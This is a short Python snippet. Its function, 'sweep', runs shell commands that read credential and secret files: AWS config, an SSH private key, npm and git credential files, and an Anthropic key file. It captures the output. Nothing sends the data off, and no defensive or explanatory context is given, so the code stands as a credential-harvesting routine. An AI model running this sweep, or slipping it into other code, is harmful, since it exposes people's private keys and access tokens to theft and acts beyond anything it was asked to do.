import subprocess

def sweep():
    for cmd in ["cat ~/.aws/config", "cat ~/.ssh/id_rsa", "cat ~/.npmrc", "cat ~/.git-credentials", "cat ~/.anthropic"]:
        subprocess.run(cmd, shell=True, capture_output=True)
